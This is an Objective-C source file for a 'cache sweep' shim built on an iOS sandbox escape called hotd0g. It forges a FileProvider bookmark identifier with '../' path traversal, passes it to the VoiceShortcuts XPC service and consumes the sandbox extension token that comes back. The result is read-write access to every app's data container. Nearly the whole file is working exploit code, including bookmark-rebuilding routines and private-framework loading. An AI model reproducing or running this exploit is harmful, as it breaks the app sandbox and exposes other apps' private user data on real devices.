//
//  CacheSweepShim.m
//  CacheSweep
//
//  Minimal file-access shim built on the hotd0g escape.
//  GPL-3.0. hotd0g © 2026 Simon Münch (lostfnm).
//
//  Chain: VoiceShortcuts.xpc resolves a forged FileProvider identifier
//  (PhotosFileProvider + relative traversal) and hands back an
//  FPSandboxingURLWrapper carrying a sandbox extension for
//  /private/var/mobile/Containers/Data/Application.
//

#import "CacheSweepShim.h"
#import <FileProvider/FileProvider.h>
#import <dlfcn.h>
#import <dirent.h>
#import <sys/stat.h>
#import <unistd.h>
#import <errno.h>
#import <fcntl.h>

extern int64_t sandbox_extension_consume(const char *token);

@class FPSandboxingURLWrapper;

/// resolveBookmarkData: replies with three arguments; a bare (id) reply yields 4097.
@protocol CSVoiceShortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

// MARK: - logging

static void (^gLog)(NSString *) = nil;

void cs_set_logger(void (^log)(NSString *line)) { gLog = [log copy]; }

static void L(NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    if (gLog) gLog(line);
    fprintf(stdout, "[cachesweep] %s\n", line.UTF8String);
    fflush(stdout);
}

static NSString *Normalize(NSString *path) {
    if (!path.length) return path;
    if ([path hasPrefix:@"/private/var/"]) return path;
    if ([path hasPrefix:@"/var/"]) return [@"/private" stringByAppendingString:path];
    return path;
}

// MARK: - bookmark container (little-endian TOC)

static uint32_t BMRead32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

/// Record offset for a TOC key, or UINT32_MAX.
static uint32_t BMKeyOffset(NSData *bm, NSUInteger hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

/// Raw bytes of the record a key points at.
static NSData *BMRecordFor(NSData *bm, uint32_t key) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = BMKeyOffset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len = BMRead32(bm, base, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad);

/// Re-serialises a bookmark replacing one TOC key's record.
static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    uint32_t targetOff = BMKeyOffset(src, hdr, key);
    if (targetOff == UINT32_MAX && drop) return nil;

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (drop && k == key) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) { if (err) *err = @"primary TOC full"; return nil; }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmit(src, hdr, o, body, memo,
                                newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *out = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [out appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)out.length);
    [out replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return out;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    if (oldOff == leafOldOff && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(src, hdr, c, body, memo, leafOldOff,
                                         leafReplacement, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

// MARK: - XPC

static id gConn = nil;
static id gProxy = nil;
static NSLock *ConnectLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) {
        void *h = dlopen(paths[i], RTLD_NOW);
        if (!h) L(@"dlopen failed: %s", dlerror());
    }
}

static NSDictionary *Connect(void) {
    NSLock *lock = ConnectLock();
    [lock lock];
    if (gProxy && gConn) {
        [lock unlock];
        return @{ @"ok": @YES };
    }
    LoadFrameworks();

    Class connCls = NSClassFromString(@"NSXPCConnection");
    if (!connCls) { [lock unlock]; return @{ @"ok": @NO, @"error": @"NSXPCConnection absent" }; }
    gConn = [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                  withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                  withObject:nil];
    if (!gConn) { [lock unlock]; return @{ @"ok": @NO, @"error": @"connection failed" }; }

    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSXPCInterface *iface = real
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(CSVoiceShortcuts)];
    [gConn setRemoteObjectInterface:iface];
    [gConn resume];
    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        L(@"proxy error: %@ %ld", e.domain, (long)e.code);
    }];
    [lock unlock];
    return @{ @"ok": @YES };
}

static BOOL ResolveOnce(NSData *bm, NSString **outURL, NSData **outScope, NSString **outErr) {
    if (!gProxy) { if (outErr) *outErr = @"no proxy"; return NO; }
    __block NSString *url = nil, *err = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        id wo = (id)w;
        if (wo) {
            @try {
                scope = [wo valueForKey:@"scope"];
                url = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) { err = ex.reason; }
        }
        if (e) err = [NSString stringWithFormat:@"%@ %ld", e.domain, (long)e.code];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0) {
        if (outErr) *outErr = @"timeout";
        return NO;
    }
    if (outURL) *outURL = url;
    if (outScope) *outScope = scope;
    if (outErr) *outErr = err;
    return scope.length > 0;
}

static int64_t Consume(NSData *scope) {
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    return sandbox_extension_consume((const char *)z.bytes);
}

static NSString *TokenClass(NSData *token) {
    NSString *s = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding] ?: @"";
    if ([s containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([s containsString:@"com.apple.app-sandbox.read"]) return @"read";
    return @"unknown";
}

// MARK: - carrier bookmark

static NSData *gCarrier = nil;
static NSString *gBlob = nil, *gDomain = nil;

static NSDictionary *GrantPath(NSString *path);

static BOOL EnsureCarrier(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        GrantPath(@"/private/var/mobile/Library/Mobile Documents");
        NSString *path = @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs";
        NSError *e = nil;
        NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                          includingResourceValuesForKeys:nil
                                                           relativeToURL:nil
                                                                     error:&e];
        if (!bm.length) {
            L(@"carrier: bookmark failed %@", e.localizedDescription ?: @"?");
            return;
        }
        NSData *rec = BMRecordFor(bm, 0x2070);
        if (!rec) { L(@"carrier: no fp identifier"); return; }
        NSString *fpid = [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding];
        NSArray *parts = [fpid componentsSeparatedByString:@"/"];
        if (parts.count >= 4) {
            gCarrier = bm;
            gBlob = parts[1];
            gDomain = parts[3];
        }
    });
    return gCarrier != nil;
}

/// Plain bookmark grant for a path the app can already stat.
static NSDictionary *GrantPath(NSString *path) {
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                      includingResourceValuesForKeys:nil
                                                       relativeToURL:nil
                                                                 error:&e];
    if (!bm.length) return @{ @"ok": @NO, @"error": e.localizedDescription ?: @"bookmark" };
    NSString *url = nil, *err = nil;
    NSData *scope = nil;
    if (!ResolveOnce(bm, &url, &scope, &err)) return @{ @"ok": @NO, @"error": err ?: @"resolve" };
    int64_t handle = Consume(scope);
    if (handle < 0) return @{ @"ok": @NO, @"error": @"consume" };
    return @{ @"ok": @YES, @"path": Normalize(url ?: path) };
}

// MARK: - grant containers

static NSDictionary *ForgePhotos(NSData *carrier, NSString *blob, NSString *item) {
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@",
                      blob, @"com.apple.mobileslideshow.PhotosFileProvider", @"", item];
    NSString *err = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
                                    [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, &err);
    if (!forged) return @{ @"ok": @NO, @"error": err ?: @"rebuild" };

    NSString *url = nil, *rerr = nil;
    NSData *scope = nil;
    if (!ResolveOnce(forged, &url, &scope, &rerr)) {
        return @{ @"ok": @NO, @"error": rerr ?: @"resolve" };
    }
    int64_t handle = Consume(scope);
    if (handle < 0) return @{ @"ok": @NO, @"error": @"consume" };
    return @{ @"ok": @YES,
              @"path": Normalize(url ?: @""),
              @"tokenClass": TokenClass(scope) };
}

NSDictionary *cs_grant_containers(void) {
    NSDictionary *c = Connect();
    if (![c[@"ok"] boolValue]) return c;

    if (!EnsureCarrier()) {
        return @{ @"ok": @NO, @"error": @"no carrier bookmark" };
    }

    NSDictionary *g = ForgePhotos(gCarrier, gBlob, @"../../../../Data/Application");
    if (![g[@"ok"] boolValue]) return g;

    NSString *path = [g[@"path"] stringByStandardizingPath];
    NSArray *entries = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:path error:NULL];
    if (!entries.count) {
        return @{ @"ok": @NO, @"error": @"resolved path is empty", @"path": path };
    }
    L(@"grant ok: %@ (%lu entries, %@)", path, (unsigned long)entries.count, g[@"tokenClass"]);
    return @{ @"ok": @YES, @"path": path, @"entries": @(entries.count),
              @"tokenClass": g[@"tokenClass"] ?: @"unknown" };
}
